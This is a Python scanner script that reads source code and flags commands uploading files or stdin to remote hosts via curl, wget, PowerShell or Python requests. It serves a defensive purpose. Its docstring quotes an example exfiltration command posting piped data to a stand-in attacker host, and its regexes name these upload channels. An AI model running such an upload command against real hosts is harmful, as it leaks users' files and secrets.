#!/usr/bin/env python3
"""Report an HTTP upload that sends file or stdin contents off the machine.

Reads a source file on stdin and prints one `<level>|<line>|<text>` per
finding, level BLOCK or WARN. Prints nothing when there is none.

Check 5's list of known exfiltration hosts misses the plainest channel of all:
`curl -X POST -d @- https://attacker.example`, which reads a file (or
whatever is piped in) and posts it to any host. That is a behaviour, so it is
detected as one, with no host list:

  * curl with -d/--data*/-F/--form whose value starts with @ (read a file or
    stdin), or -T/--upload-file;
  * wget --post-file / --body-file;
  * PowerShell Invoke-WebRequest / Invoke-RestMethod with -InFile;
  * Python requests.post/put with files= or an open() in the call.

The destination decides the severity. A literal non-loopback URL is BLOCK.
A loopback URL (a local test server) is not reported. A destination that is
not a literal (a variable) is WARN: it may be an honest upload to a
configured endpoint, and a reviewer should look at where it points.
"""
import re
import sys

UPLOAD = re.compile(
    r"\bcurl\b[^\n]*?(?:\s(?:-d|--data(?:-binary|-raw|-urlencode)?|-F|--form)(?:\s+|=)['\"]?(?:[\w.-]+=)?@"
    r"|\s(?:-T|--upload-file)(?:\s+|=))"
    r"|\bwget\b[^\n]*?\s--(?:post|body)-file(?:\s+|=)"
    r"|\b(?:Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\b[^\n]*?\s-InFile\b"
    r"|\brequests\s*\.\s*(?:post|put|patch)\s*\([^\n]*?(?:\bfiles\s*=|\bopen\s*\()",
    re.IGNORECASE,
)

URL = re.compile(r"https?://([^/\s'\"$`)]+)", re.IGNORECASE)
LOOPBACK = re.compile(r"^(?:localhost|127(?:\.\d+){3}|\[::1\]|0\.0\.0\.0)(?::\d+)?$", re.IGNORECASE)


def statements(text):
    lines = text.split("\n")
    i = 0
    while i < len(lines):
        start = i
        buf = lines[i]
        while buf.rstrip().endswith(("\\", "`")) and i + 1 < len(lines):
            i += 1
            buf = buf.rstrip()[:-1] + " " + lines[i]
        yield start + 1, buf
        i += 1


def findings(text):
    out = []
    for no, stmt in statements(text):
        if stmt.lstrip().startswith("#") or not UPLOAD.search(stmt):
            continue
        hosts = URL.findall(stmt)
        if not hosts:
            out.append(("WARN", no, stmt.strip()[:130]))
        elif any(not LOOPBACK.match(h) for h in hosts):
            out.append(("BLOCK", no, stmt.strip()[:130]))
    return out


def main():
    for level, no, stmt in findings(sys.stdin.read()):
        print("%s|%d|%s" % (level, no, stmt))


if __name__ == "__main__":
    main()
